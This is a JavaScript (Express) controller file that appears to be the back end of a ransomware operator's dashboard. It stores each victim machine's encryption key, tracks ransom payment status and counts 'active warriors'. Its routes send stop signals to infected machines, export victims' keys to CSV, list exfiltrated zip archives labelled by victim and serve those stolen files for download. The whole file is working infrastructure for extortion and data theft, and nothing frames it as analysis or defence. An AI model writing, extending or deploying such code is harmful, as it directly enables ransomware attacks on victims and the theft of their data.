import pool from '../db.js';
import { Parser } from 'json2csv';
import dayjs from 'dayjs';
import path from 'path';
import fs from 'fs'; // For file download size

const UPLOADS_DIR = 'uploads/';

// --- Helper Functions ---
function sanitizeFilename(filename) {
    // Basic sanitization: remove path traversal attempts and limit character set
    return path.basename(filename).replace(/[^a-zA-Z0-9_.-]/g, '_');
}

// --- Route Handlers (Protected by auth middleware) ---

// 1. Set Stop Signal (/api/dashboard/set_stop_signal)
export const setStopSignal = async (req, res) => {
  const { machine_id } = req.body;

  if (!machine_id) {
    return res.status(400).json({ success: false, error: 'Machine ID not provided.' });
  }

  try {
    const sql = 'UPDATE machine_keys SET stop_signal = 1 WHERE machine_id = $1';
    const result = await pool.query(sql, [machine_id]);

    if (result.rowCount > 0) {
      console.log(`Stop signal set for machine_id: ${machine_id}`);
      res.status(200).json({ success: true, message: 'Stop signal sent successfully.' });
    } else {
      res.status(404).json({ 
        success: false, 
        error: 'No rows updated. Check if machine_id exists.' 
      });
    }
  } catch (error) {
    console.error(`Failed to set stop signal for ${machine_id}:`, error);
    res.status(500).json({ success: false, error: 'Database error setting stop signal.' });
  }
};

// 2. Get Stats (/api/dashboard/stats)
export const getStats = async (req, res) => {
  try {
    const statsQuery = `
      SELECT 
        (SELECT COUNT(*) FROM machine_keys) AS "totalEncrypted",
        (SELECT COUNT(*) FROM machine_keys WHERE status = 'paid') AS "machinePaid",
        (SELECT COUNT(*) FROM machine_keys WHERE stop_signal = 1) AS "machineTerminated"
    `;
    const result = await pool.query(statsQuery);
    
    // Handle potential null/undefined results if table is empty
    const stats = result.rows[0] || { totalEncrypted: 0, machinePaid: 0, machineTerminated: 0 };

    const totalEncrypted = parseInt(stats.totalEncrypted || 0, 10);
    const machinePaid = parseInt(stats.machinePaid || 0, 10);
    const machineTerminated = parseInt(stats.machineTerminated || 0, 10);

    const activeWarriors = totalEncrypted - machinePaid;

    res.status(200).json({
      totalEncrypted,
      machinePaid,
      machineTerminated,
      activeWarriors,
    });
  } catch (error) {
    console.error('Error fetching stats:', error);
    res.status(500).json({ message: 'Server error fetching stats.' });
  }
};

// 3. Get Victims (/api/dashboard/victims)
export const getVictims = async (req, res) => {
  try {
    const sql = `
      SELECT key_id, machine_id, encryption_key, received_date, status, stop_signal, zip_filename 
      FROM machine_keys 
      ORDER BY received_date DESC
    `;
    const result = await pool.query(sql);
    
    // Format date for display
    const victims = result.rows.map(row => ({
      ...row,
      received_date: row.received_date ? dayjs(row.received_date).format('YYYY-MM-DD HH:mm:ss') : null,
      zip_filename: row.zip_filename
    }));
    
    res.status(200).json(victims);
  } catch (error) {
    console.error('Error fetching victims:', error);
    res.status(500).json({ message: 'Server error fetching victims.' });
  }
};

// 4. Mark as Paid (/api/dashboard/mark-paid)
export const markPaid = async (req, res) => {
  const { key_id } = req.body;

  if (!key_id) {
    return res.status(400).json({ message: 'Key ID is required.' });
  }

  try {
    const sql = "UPDATE machine_keys SET status = 'paid' WHERE key_id = $1";
    const result = await pool.query(sql, [key_id]);

    if (result.rowCount > 0) {
      console.log(`Marked key_id ${key_id} as paid.`);
      res.status(200).json({ success: true, message: 'Marked as paid.' });
    } else {
      res.status(404).json({ success: false, message: 'Machine key not found.' });
    }
  } catch (error) {
    console.error(`Error marking key_id ${key_id} as paid:`, error);
    res.status(500).json({ message: 'Server error marking as paid.' });
  }
};

// 5. Export CSV (/api/dashboard/export-csv)
export const exportCsv = async (req, res) => {
  try {
    const sql = "SELECT machine_id, encryption_key, received_date, status FROM machine_keys ORDER BY received_date DESC";
    const result = await pool.query(sql);
    
    if (result.rows.length === 0) {
      return res.status(404).send('No victim data found to export.');
    }

    const fields = ['S.N', 'machine_id', 'encryption_key', 'received_date', 'status'];
    const data = result.rows.map((row, index) => ({
      'S.N': index + 1,
      machine_id: row.machine_id,
      encryption_key: row.encryption_key, // Consider masking this for security?
      received_date: row.received_date ? dayjs(row.received_date).format('YYYY-MM-DD HH:mm:ss') : null,
      status: row.status,
    }));
    
    const json2csvParser = new Parser({ fields });
    const csv = json2csvParser.parse(data);

    res.header('Content-Type', 'text/csv');
    res.attachment('machine_keys_export.csv'); // Changed filename slightly
    res.send(csv);

  } catch (error) {
    console.error('Error exporting CSV:', error);
    res.status(500).json({ message: 'Server error exporting data.' });
  }
};

// 6. Get Payloads (/api/dashboard/payloads)
export const getPayloads = async (req, res) => {
  try {
    const sql = `
        SELECT 
            key_id as id, 
            machine_id, 
            received_date as "receivedTime", 
            zip_filename,
            status
        FROM machine_keys 
        WHERE zip_filename IS NOT NULL 
        ORDER BY received_date DESC
    `;
    const result = await pool.query(sql);

    // Prepare data for the Data Collection cards
    const payloads = result.rows.map(row => {
        // Generate an alias (e.g., first part of machine ID)
        const alias = row.machine_id ? `victim-${row.machine_id.substring(0, 8)}` : `unknown-${row.id}`;
        
        // Try to get file size (could be slow for many files)
        let zipSize = 'N/A';
        if (row.zip_filename) {
            try {
                const filePath = path.join(UPLOADS_DIR, row.zip_filename);
                if (fs.existsSync(filePath)) {
                    const stats = fs.statSync(filePath);
                    const fileSizeInBytes = stats.size;
                    const units = ['B', 'KB', 'MB', 'GB', 'TB'];
                    let i = 0;
                    let size = fileSizeInBytes;
                    while (size >= 1024 && i < units.length - 1) {
                        size /= 1024;
                        i++;
                    }
                    zipSize = `${size.toFixed(1)} ${units[i]}`;
                }
            } catch (statError) {
                console.error(`Could not get size for ${row.zip_filename}:`, statError);
            }
        }

        return {
            id: row.id,
            alias: alias,
            machineId: row.machine_id,
            receivedTime: row.receivedTime, // Already a Date object or null
            zipSize: zipSize,
            zipFilename: row.zip_filename, // Send filename for download link
            status: row.status // Include payment status
        };
    });

    res.status(200).json(payloads);
  } catch (error) {
    console.error('Error fetching payloads:', error);
    res.status(500).json({ message: 'Server error fetching payload data.' });
  }
};


// 7. Download File (/api/dashboard/download/:filename)
export const downloadFile = (req, res) => {
    try {
        const requestedFilename = req.params.filename;
        
        // **IMPORTANT SECURITY:** Sanitize the filename to prevent path traversal
        const safeFilename = sanitizeFilename(requestedFilename);
        if (safeFilename !== requestedFilename) {
             console.warn(`Attempted path traversal or invalid filename: ${requestedFilename}`);
             return res.status(400).send('Invalid filename.');
        }

        const filePath = path.join(UPLOADS_DIR, safeFilename);

        // Check if file exists
        if (fs.existsSync(filePath)) {
            console.log(`Download requested for: ${filePath}`);
            // Set headers for download
            res.download(filePath, safeFilename, (err) => {
                if (err) {
                    // Handle errors that occur *after* headers may have been sent
                    console.error(`Error sending file ${safeFilename}:`, err);
                    // Avoid sending another response if headers are already sent
                    if (!res.headersSent) {
                        res.status(500).send('Could not download the file.');
                    }
                }
            });
        } else {
            console.warn(`Download failed: File not found - ${filePath}`);
            res.status(404).send('File not found.');
        }
    } catch (error) {
        console.error('Error during file download:', error);
        res.status(500).send('Server error during download.');
    }
};
